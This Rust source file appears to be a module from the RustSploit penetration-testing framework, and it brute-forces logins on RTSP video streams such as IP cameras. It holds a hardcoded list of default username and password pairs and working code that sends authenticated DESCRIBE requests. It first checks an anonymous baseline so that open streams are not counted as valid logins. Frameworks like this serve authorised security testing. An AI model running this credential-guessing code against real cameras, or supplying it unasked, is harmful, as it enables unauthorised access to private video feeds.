//! RTSP credential probe — DESCRIBE with HTTP-Basic, classify by status.

use crate::module::{ModuleCtx, ModuleOutcome};
use anyhow::{Context, Result};
use std::time::Duration;

use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::LoginResult;
use crate::utils::creds_helper::{self, CredsRun};
use colored::Colorize;

const DEFAULT_PORT: u16 = 554;

const DEFAULTS: &[(&str, &str)] = &[
    ("admin", "admin"),
    ("admin", ""),
    ("admin", "1234"),
    ("admin", "12345"),
    ("admin", "password"),
    ("root", "root"),
    ("root", "12345"),
    ("user", "user"),
    ("guest", "guest"),
];

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "RTSP Bruteforce".to_string(),
        description: "Tests RTSP DESCRIBE auth (HTTP-Basic) on a given path. Single-target — \
             scheduler does fan-out."
            .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec!["https://www.rfc-editor.org/rfc/rfc7826".to_string()],
        disclosure_date: None,
        rank: ModuleRank::Normal,
        default_port: Some(554),
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("rtsp_bruteforce requires a single-host target")?;
    // Resolve host/port (honours per-request/`setg port` and a `host:port`
    // target) via the shared resolver every creds module uses.
    let (host, port) = crate::utils::creds_helper::parse_host_port(
        target,
        creds_helper::effective_port(DEFAULT_PORT),
    )?;

    // Baseline: one DESCRIBE with NO credentials. A camera that answers 200 to
    // an anonymous request on the configured path serves an open stream — a
    // credentialed 200 then proves nothing, and every pair would be a false
    // positive. Only when the server challenges (401) does a credentialed 200
    // confirm a real login.
    let timeout = Duration::from_secs(
        crate::tenant::resolve()
            .global_options()
            .try_get("timeout")
            .and_then(|v| v.trim().parse::<u64>().ok())
            .unwrap_or(5)
            .clamp(1, 60),
    );
    let path = crate::tenant::resolve()
        .global_options()
        .try_get("rtsp_path")
        .unwrap_or_else(|| "/".to_string());
    // Prompt-harvest dry run: no network work against the placeholder host —
    // the helper call below only drives prompts and returns.
    let base = crate::utils::sanitize::build_base_url("rtsp", &host, port);
    let normalized_path = if path.starts_with('/') {
        path.clone()
    } else {
        format!("/{path}")
    };
    let anonymous_status = if ctx.prompt_only {
        None
    } else {
        describe_status(&host, port, &normalized_path, None, timeout).await
    };
    let server_enforces_auth = match anonymous_status {
        Some(code) => {
            if code != 401 {
                crate::mprintln!(
                    "{}",
                    format!(
                        "[!] {}{} answered {code} WITHOUT credentials — \
                         credentialed 200s will not be reported as valid",
                        base, normalized_path
                    )
                    .yellow()
                );
            }
            code == 401
        }
        // No baseline answer (timeout / non-RTSP): keep probing, but do not
        // treat a bare 200 as proof either — the verdict below requires the
        // challenge we just failed to observe.
        None => false,
    };

    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "rtsp",
            default_port: DEFAULT_PORT,
            source_module: "creds/generic/rtsp_bruteforce",
            defaults: DEFAULTS,
            password_only: false,
            skip_precheck: false,
        },
        move |host: String, port: u16, user: String, pass: String, timeout: Duration| {
            let path = path.clone();
            async move {
                probe(
                    &host,
                    port,
                    &user,
                    &pass,
                    timeout,
                    &path,
                    server_enforces_auth,
                )
                .await
            }
        },
    )
    .await
}

/// Send one DESCRIBE and return the numeric RTSP status code, or None when no
/// parseable status line came back.
async fn describe_status(
    host: &str,
    port: u16,
    path: &str,
    auth: Option<&str>,
    timeout: Duration,
) -> Option<u16> {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let addr = crate::utils::network::format_host_port(host, port);
    let mut stream = crate::utils::creds_helper::connect_with_timeout(&addr, timeout)
        .await
        .ok()?;
    let auth_line = match auth {
        Some(basic) => format!("Authorization: Basic {}\r\n", basic),
        None => String::new(),
    };
    let base = crate::utils::sanitize::build_base_url("rtsp", host, port);
    let slash = if path.starts_with('/') { "" } else { "/" };
    let req = format!(
        "DESCRIBE {base}{slash}{path} RTSP/1.0\r\nCSeq: 1\r\nUser-Agent: rustsploit/rtsp_bruteforce\r\n{auth_line}\r\n"
    );
    if tokio::time::timeout(timeout, stream.write_all(req.as_bytes()))
        .await
        .ok()?
        .is_err()
    {
        return None;
    }
    let mut buf = [0u8; 1024];
    let n = tokio::time::timeout(timeout, stream.read(&mut buf))
        .await
        .ok()?
        .ok()?;
    if n < 12 {
        return None;
    }
    let text = match buf.get(..n) {
        Some(bytes) => String::from_utf8_lossy(bytes).to_string(),
        None => return None,
    };
    let status_line = text.lines().next().unwrap_or("").trim();
    status_line
        .strip_prefix("RTSP/1.0 ")
        .or_else(|| status_line.strip_prefix("RTSP/2.0 "))
        .and_then(|rest| rest.split_whitespace().next())
        .and_then(|c| c.parse::<u16>().ok())
}

async fn probe(
    host: &str,
    port: u16,
    user: &str,
    pass: &str,
    timeout: Duration,
    path: &str,
    server_enforces_auth: bool,
) -> LoginResult {
    use base64::Engine as _;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let addr = crate::utils::network::format_host_port(host, port);
    let mut stream = match crate::utils::creds_helper::connect_with_timeout(&addr, timeout).await {
        Ok(s) => s,
        Err(e) => {
            return LoginResult::Error {
                message: format!("connect: {e}"),
                retryable: true,
            };
        }
    };

    let basic = base64::engine::general_purpose::STANDARD.encode(format!("{}:{}", user, pass));
    let base = crate::utils::sanitize::build_base_url("rtsp", host, port);
    let slash = if path.starts_with('/') { "" } else { "/" };
    let req = format!(
        "DESCRIBE {base}{slash}{path} RTSP/1.0\r\n\
         CSeq: 1\r\n\
         User-Agent: rustsploit/rtsp_bruteforce\r\n\
         Authorization: Basic {basic}\r\n\r\n"
    );

    match tokio::time::timeout(timeout, stream.write_all(req.as_bytes())).await {
        Ok(Ok(())) => {}
        Ok(Err(e)) => {
            return LoginResult::Error {
                message: format!("write: {e}"),
                retryable: true,
            };
        }
        Err(e) => {
            return LoginResult::Error {
                message: format!("write timeout: {e}"),
                retryable: true,
            };
        }
    }

    let mut buf = [0u8; 1024];
    let n = match tokio::time::timeout(timeout, stream.read(&mut buf)).await {
        Ok(Ok(n)) => n,
        Ok(Err(e)) => {
            return LoginResult::Error {
                message: format!("read: {e}"),
                retryable: true,
            };
        }
        Err(e) => {
            return LoginResult::Error {
                message: format!("read timeout: {e}"),
                retryable: true,
            };
        }
    };
    if n < 12 {
        return LoginResult::Error {
            message: "short response".to_string(),
            retryable: true,
        };
    }
    // Parse the RTSP status line. A well-formed `RTSP/x.x <code>` response means
    // the server ANSWERED: 200 is a hit; any other code (401/403 auth reject, 404
    // wrong path, 3xx/5xx, …) is a definitive negative for THIS credential — not a
    // connection error. Classifying these as AuthFailed (not Error) keeps them out
    // of the retry path and the consecutive-error lockout/give-up heuristics, so a
    // live-but-rejecting host isn't mistaken for a dead/erroring one. Only a reply
    // that isn't an RTSP status line at all (wrong service, garbage) is an error.
    let text = match buf.get(..n) {
        Some(bytes) => String::from_utf8_lossy(bytes).to_string(),
        None => {
            return LoginResult::Error {
                message: "response slice out of range".to_string(),
                retryable: false,
            };
        }
    };
    // Use lines() to handle both \r\n and \n line endings. Some RTSP servers
    // (especially embedded/cheap cameras) only send \n separators, which the
    // old split("\r\n") would treat as one giant line and fail to parse.
    let status_line = text.lines().next().unwrap_or("").trim();
    let code = status_line
        .strip_prefix("RTSP/1.0 ")
        .or_else(|| status_line.strip_prefix("RTSP/2.0 "))
        .and_then(|rest| rest.split_whitespace().next())
        .and_then(|c| c.parse::<u16>().ok());
    match code {
        Some(200) if server_enforces_auth => LoginResult::Success,
        Some(200) => {
            // The same resource answered the anonymous baseline too — the 200
            // says nothing about these credentials.
            tracing::debug!(
                "rtsp {addr}: 200 but the path is not auth-protected (anonymous baseline also succeeded)"
            );
            LoginResult::AuthFailed
        }
        Some(other) => {
            // 404 for every credential usually means `setg rtsp_path` is wrong, not
            // that the creds are — surfaced at debug so -v shows it without spamming.
            tracing::debug!("rtsp {addr}: status {other} ({status_line})");
            LoginResult::AuthFailed
        }
        None => LoginResult::Error {
            message: format!(
                "non-RTSP response: {}",
                crate::utils::sanitize::scrub_stored_text(status_line)
            ),
            retryable: false,
        },
    }
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/rtsp_bruteforce",
    native
);
